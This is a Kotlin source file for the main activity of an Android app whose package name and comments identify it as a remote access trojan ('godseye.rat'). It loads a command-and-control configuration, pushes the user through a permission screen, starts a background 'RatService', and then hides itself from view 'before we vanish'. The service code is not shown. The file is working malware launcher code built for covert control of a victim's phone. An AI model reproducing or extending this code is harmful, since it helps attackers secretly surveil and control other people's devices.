package com.godseye.rat

import android.app.Activity
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper

class MainActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Load C2 config
        Config.load(this)

        // Check permissions
        if (!PermissionGate.hasAll(this)) {
            // Go to permission screen — it will start the service when done
            startActivity(Intent(this, PermActivity::class.java))
            finish()
            return
        }

        // All permissions granted — start service after short delay
        // so Activity fully initialises before we vanish
        Handler(Looper.getMainLooper()).postDelayed({
            startRatService()
            moveTaskToBack(true)
            finish()
        }, 300)
    }

    private fun startRatService() {
        val svc = Intent(this, RatService::class.java)
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(svc)
            } else {
                startService(svc)
            }
        } catch (t: Throwable) {
            // If foreground service fails, try plain start
            try { startService(svc) } catch (_: Throwable) {}
        }
    }
}
